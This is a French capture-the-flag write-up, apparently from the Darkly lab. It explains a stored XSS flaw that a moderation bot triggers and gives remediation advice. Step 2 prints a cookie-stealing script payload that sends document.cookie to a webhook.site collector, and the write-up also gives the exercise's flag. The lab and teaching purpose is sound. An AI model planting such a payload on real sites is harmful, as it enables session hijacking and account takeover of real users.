# Faille 03 — XSS stocké (contre le bot de modération)

**OWASP :** A03:2021 – Injection (Cross-Site Scripting)
**Flag :** `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}`

## De quoi il s’agit
XSS stocké (persistant) : l’entrée de l’attaquant est enregistrée côté serveur
puis rendue plus tard **sans encodage de sortie** dans le navigateur d’un autre
utilisateur, ce qui exécute du JavaScript arbitraire dans *sa* session.

## Comment la faille fonctionne
1. Le forum annonce : *« Every new post is opened by our automated moderation
   bot for review, usually within a minute. »* → un client automatisé
   privilégié va rendre notre contenu.

   ![avis du bot](Resources/sxss1.png)
   ![nouveau commentaire](Resources/sxss2.png)

2. Nous plantons un script voleur de cookies. Il se déclenche dans le contexte
   du **bot** :

   ```html
   <script>fetch('https://webhook.site/<id>?c='+encodeURIComponent(document.cookie))</script>
   ```

   ![payload stocké](Resources/sxss4.png)

3. Le bot le rend et notre collecteur reçoit ses cookies — et le flag.

   ![exfiltration + flag](Resources/sxss5.png)

## Conséquences
Vol de session / prise de contrôle du compte de tout utilisateur (ici, le bot
de modération) qui consulte le contenu de l’attaquant — le cookie n’est **pas
`HttpOnly`**, donc `document.cookie` renvoie le jeton de session brut.

## Comment cela aurait pu être évité (remédiation)
- **Encodage de sortie adapté au contexte** de tout contenu utilisateur au
  rendu (le correctif principal).
- Définir les cookies de session **`HttpOnly`**, `Secure`, `SameSite` — un
  script qui s’exécute ne peut alors toujours pas lire le cookie.
- Déployer une **Content-Security-Policy** stricte pour bloquer les scripts
  inline / d’exfiltration. Trois couches indépendantes ; Darkly n’en a aucune.
